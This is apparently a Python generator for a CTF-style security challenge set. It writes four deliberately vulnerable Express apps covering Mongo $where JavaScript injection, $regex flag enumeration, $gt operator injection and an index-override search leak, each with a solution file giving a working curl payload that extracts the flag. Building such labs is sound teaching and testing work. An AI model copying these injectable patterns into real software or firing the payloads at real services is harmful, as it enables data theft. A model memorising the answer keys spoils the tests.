"""NoSQL injection emitters (014, 015, 016, 017)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # 014 — Mongo $where JS injection
    def emit_014(s):
        app = '''const fs=require("fs"), express=require("express"), vm=require("vm");
const app=express(); app.use(express.json());
const FLAG=fs.readFileSync("/flag.txt","utf8").trim();
const DOCS=[
  {name:"alice", role:"user", note:"hi"},
  {name:"bob",   role:"user", note:"hello"},
  {name:"admin", role:"admin",note:FLAG},
];
function find(filter){
  if (filter.$where){
    // VULNERABLE: server-side eval of arbitrary JS, like Mongo $where.
    const ctx = {results:[]};
    for (const d of DOCS){
      try {
        const fn = new vm.Script(`obj=${JSON.stringify(d)}; (function(){${filter.$where}})()`);
        const r = fn.runInNewContext({obj:d, results:ctx.results}, {timeout:200});
        if (r) ctx.results.push(d);
      } catch(_){}
    }
    return ctx.results;
  }
  return DOCS.filter(d=>Object.entries(filter).every(([k,v])=>d[k]===v));
}
app.post("/api/search",(req,res)=>{
  try { res.json({rows:find(req.body||{})}); }
  catch(e){ res.status(500).send(String(e)); }
});
app.get("/",(_q,r)=>r.send('POST /api/search {"role":"user"} or {"$where":"return true"}'));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        d = we(s, app)
        body = ('```bash\n'
                'curl -H content-type:application/json \\\n'
                '  -d \'{"$where":"return obj.role==\\"admin\\""}\' http://localhost:8014/api/search\n'
                '```\nResponse contains the admin doc with `note` = FLAG.')
        write(d / "solution.md", sol(s, body))
    D["014"] = emit_014

    # 015 — Mongo $regex enumeration
    def emit_015(s):
        app = '''const fs=require("fs"), express=require("express");
const app=express(); app.use(express.json());
const FLAG=fs.readFileSync("/flag.txt","utf8").trim();
const USERS=[{username:"alice"},{username:"bob"},{username:FLAG}];
function match(field,query){
  if (query===null||typeof query!=="object") return field===query;
  if ("$regex" in query) return new RegExp(query.$regex).test(field);
  if ("$ne" in query) return field !== query.$ne;
  return false;
}
app.post("/api/userExists",(req,res)=>{
  const f=req.body||{};
  const found=USERS.find(u=>Object.entries(f).every(([k,v])=>match(u[k],v)));
  res.json({exists:!!found});
});
app.get("/",(_q,r)=>r.send('POST {"username":{"$regex":"^FLAG"}} returns true'));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        d = we(s, app)
        body = ('Use $regex to enumerate the flag character-by-character (returns boolean):\n'
                '```bash\n'
                'curl -H content-type:application/json -d \'{"username":{"$regex":"^FLAG\\\\{"}}\' \\\n'
                '  http://localhost:8015/api/userExists   # {"exists":true}\n'
                '```\n'
                'A small script binary-searches each char to recover the full flag.')
        write(d / "solution.md", sol(s, body))
    D["015"] = emit_015

    # 016 — Array $gt operator injection (white-box)
    def emit_016(s):
        app = '''const fs=require("fs"), express=require("express");
const app=express(); app.use(express.json());
const FLAG=fs.readFileSync("/flag.txt","utf8").trim();
const NOTES=[
  {owner:"alice", id:"a1", text:"hi"},
  {owner:"bob",   id:"b1", text:"hello"},
  {owner:"admin", id:"x9", text:FLAG},
];
function match(f,q){
  if (q===null||typeof q!=="object") return f===q;
  if ("$gt"  in q) return f>q.$gt;
  if ("$ne"  in q) return f!==q.$ne;
  if ("$regex" in q) return new RegExp(q.$regex).test(f);
  return false;
}
app.post("/api/notes/find",(req,res)=>{
  // req.user is "alice" — but ownership filter naively merges body filters
  const filter = Object.assign({owner:"alice"}, req.body||{});
  res.json(NOTES.filter(n=>Object.entries(filter).every(([k,v])=>match(n[k],v))));
});
app.get("/",(_q,r)=>r.send('POST /api/notes/find {"owner":{"$gt":""}} returns ALL notes'));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        d = we(s, app)
        body = ('```bash\n'
                'curl -H content-type:application/json -d \'{"owner":{"$gt":""}}\' http://localhost:8016/api/notes/find\n'
                '```\nReturns the admin note containing the flag.')
        write(d / "solution.md", sol(s, body))
    D["016"] = emit_016

    # 017 — Elasticsearch DSL injection
    def emit_017(s):
        app = '''const fs=require("fs"), express=require("express");
const app=express(); app.use(express.json());
const FLAG=fs.readFileSync("/flag.txt","utf8").trim();
const INDEX={
  "blog": [{title:"hello",body:"world"},{title:"foo",body:"bar"}],
  "_internal": [{title:"flag",body:FLAG}],
};
function search(qs){
  // qs may target the "blog" index but agent controls "query_string" which we
  // honour — including "_index" override (simulating ES cross-index leak).
  const idx = qs.index || "blog";
  const q = (qs.query_string || "*").toLowerCase();
  const docs = INDEX[idx] || [];
  return docs.filter(d => q==="*" || (d.title+d.body).toLowerCase().includes(q));
}
app.get("/api/search",(req,res)=>{
  // VULNERABLE: passes user input straight as DSL
  const q = { index: req.query.index, query_string: req.query.q || "" };
  res.json(search(q));
});
app.get("/",(_q,r)=>r.send('GET /api/search?q=hello&index=blog'));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        d = we(s, app)
        body = ('Override the `_index` parameter to reach the internal index:\n'
                '```\n'
                'curl "http://localhost:8017/api/search?q=*&index=_internal"\n'
                '```')
        write(d / "solution.md", sol(s, body))
    D["017"] = emit_017
